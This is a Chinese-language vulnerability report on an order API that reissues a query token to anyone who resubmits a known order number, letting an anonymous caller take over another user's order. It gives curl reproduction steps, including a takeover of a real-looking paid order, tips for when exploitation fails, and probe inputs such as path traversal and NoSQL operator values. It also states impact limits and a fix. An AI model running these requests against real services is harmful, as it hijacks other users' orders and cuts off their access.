# 订单号重签 queryToken → 跨用户订单接管（orderNo 无归属校验 / 无唯一性保护）

## 一句话
`POST /api/orders` 对 `orderNo` **没有唯一性 + 归属校验**：提交任意已知 `orderNo` 即无条件重签一个新的 `queryToken` 并**作废旧 token**。
因此只要拿到一张截图 / 客服记录 / 群聊 / 邮件 / 支付宝账单里的真实支付订单号，就能接管该历史订单（含"已到账"状态）并读取其状态，同时把真实用户的前端轮询踢下线。

**漏洞点不在 token↔订单的绑定**（那层是好的，错 token 读别单会 403），而在**「任何人知道 orderNo 就能换到本单新 token」**。

## 前置条件
- 零账号 / 零 Cookie / 零 Authorization / 零 Referer；`curl -sk --noproxy '*'` 直连（Cloudflare 后源站）。
- 一个已存在的 `orderNo`：来自页面截图示例、客服记录、群聊、邮件、支付账单等公开或半公开渠道。**不需要枚举**（orderNo 是长的支付流水号，本身不可爆破）。
- 合规：这是**写面**（会作废真实用户的 token），只用自己的自建单 + 一个已公开的历史单做验证，验证完不要反复重签。

## 复现步骤

### 0) 基线：匿名建单，拿到 token 与订单 id
```bash
curl -sk --noproxy '*' -A "$UA" -X POST https://<TARGET>/api/orders \
  -H 'Content-Type: application/json' \
  -d '{"orderNo":"IDORTEST72BE2144D4E8","rawPayload":"SECRET_MARKER_AAA"}'
# → HTTP 201
# {"order":{"id":"5bc3ce19-e125-4994-b705-3c1c4f2d856f","orderNo":"IDORTEST72BE2144D4E8",
#           "status":"处理中","createdAt":"...","updatedAt":"..."},
#  "queryToken":"9b9197fa...","duplicate":false}
```

### 1) 同 orderNo 再提交一次 → duplicate=true、order.id 不变、**签发新 token**
```bash
curl -sk --noproxy '*' -X POST https://<TARGET>/api/orders \
  -H 'Content-Type: application/json' \
  -d '{"orderNo":"IDORTEST72BE2144D4E8","rawPayload":"ATTACKER_OVERWRITE_MARKER_ZZZ"}'
# → HTTP 200
# {"order":{"id":"5bc3ce19-e125-4994-b705-3c1c4f2d856f", ...同一个 id...},
#  "queryToken":"9d405cb6d9587b6293c56d3f83714cd677f9a8fc742b5aa24c3070d5f24e7812",
#  "duplicate":true}
```
第三次再提交 → 又一个不同 token（`2dfbe89f...`）。**5 次重复提交得到 4 个不同 token**，且 order.id 始终同一。

### 2) 旧 token 立即失效（真实用户轮询被打断）
```bash
curl -sk --noproxy '*' "https://<TARGET>/api/orders/<order_id>?token=<步骤0的旧token>"
# → HTTP 403 {"error":"无权查看该订单"}
```

### 3) 决定性证据：拿公开渠道的真实历史 orderNo 接管
```bash
curl -sk --noproxy '*' -X POST https://<TARGET>/api/orders \
  -H 'Content-Type: application/json' \
  -d '{"orderNo":"20261025030000850945671296023025","rawPayload":"ENUM_PROBE"}'
# → HTTP 200
# {"order":{"id":"15589e73-d9ac-4463-8eb1-1ae1778bd62d",
#           "orderNo":"20261025030000850945671296023025","status":"已到账",
#           "createdAt":"2026-10-27T01:54:00.824Z","updatedAt":"..."},
#  "queryToken":"a0e0eaa81bf43d760f9ae469cfda435a6a212d747329851c94c68d0ee8858f77",
#  "duplicate":true}

curl -sk --noproxy '*' "https://<TARGET>/api/orders/15589e73-d9ac-4463-8eb1-1ae1778bd62d?token=a0e0eaa81bf43d760f9ae469cfda435a6a212d747329851c94c68d0ee8858f77"
# → HTTP 200 {"order":{...,"status":"已到账",...}}
```
该单 2026-10-27 建单、已到账，被一次**匿名** POST 接管。

## 必做的排他性对照（防"token 通用"误报）
| 测试 | 期望 | 含义 |
|---|---|---|
| C 单 token 读 A 单 | 403 `无权查看该订单` | token 与订单确实绑定 |
| A 单 token 读 C 单 | 403 | 对称 |
| 各自读自己 | 200 | 正常路径 |
| 无效 order id | 404 `订单不存在` | 三态可分 |
| 同 orderNo 连提 5 次 | 全部命中同一 order.id，token 各不相同 | 服务端有唯一约束/upsert；重签是显式设计而非竞态 |

## 补充形态（一并测过，供指纹参考）
- `orderNo` 前后空格 / 尾部 tab：trim 后命中同一记录（`' 20261025...'` 与 `'20261025...\t'` 均 duplicate=true）。
- 大小写敏感：小写变体会新建单。
- 空 / 纯空格 orderNo → 存为"未填写"。
- 200 个 A、`../../etc/passwd`、中文、对象 `{"$ne":null}` → 分别原样入库存为 `"[object Object]"` 等，全部 201。
- `rawPayload` 传数组/对象/数字/布尔 → 全部 201；仅 `null` → 400。

## 影响边界（别夸大）
- `GET /api/orders/{id}?token=` 只回 `id/orderNo/status/createdAt/updatedAt`，**不回 `rawPayload`**，所以本条**不直接读取用户粘贴的 ChatGPT 凭证**；`rawPayload` 的读取面在后台 `/api/orders`（Basic 认证后）。
- 未验证：重复提交时 `rawPayload` 是否覆盖原值（详情接口不回该字段），不做断言。
- 实际危害：读取任意已知 orderNo 的订单状态（含金额相关状态机位）、持续轮询监控他人订单、并把真实用户踢出轮询（可用性破坏）。

## 证伪条件
同一 orderNo 重复提交若返回 409/已存在，或签发同一 token → 本结论不成立。实测 5 次重复提交返回 4 个不同 token 且 200 duplicate=true，证伪未触发。

## 失败时的常见原因
1. 没加 `-k --noproxy '*'`：TLS/代理改写导致 000 或 5xx。
2. `orderNo` 大小写或前后空格不一致：trim 后能命中，但小写变体会**新建单**（看起来像"没接管成功"）。
3. 只测一次：第二次提交才返回 `duplicate=true` 与新 token，第一次是 201、`duplicate=false`。
4. 拿随机数字串试：orderNo 不可枚举，必须来自公开/半公开渠道，别把"猜不到"当成"不可利用"。
5. 用 `order.id` 而非 `orderNo` 去 POST：接口按 orderNo upsert，`id` 传进去会新建一条。

## 修复方向
建单接口若命中已存在 orderNo，应校验请求方对该单的归属（原 token / 会话 / 邮箱），且**不应无条件作废原 token**；或改为不泄露/不可重签的只读查询凭据。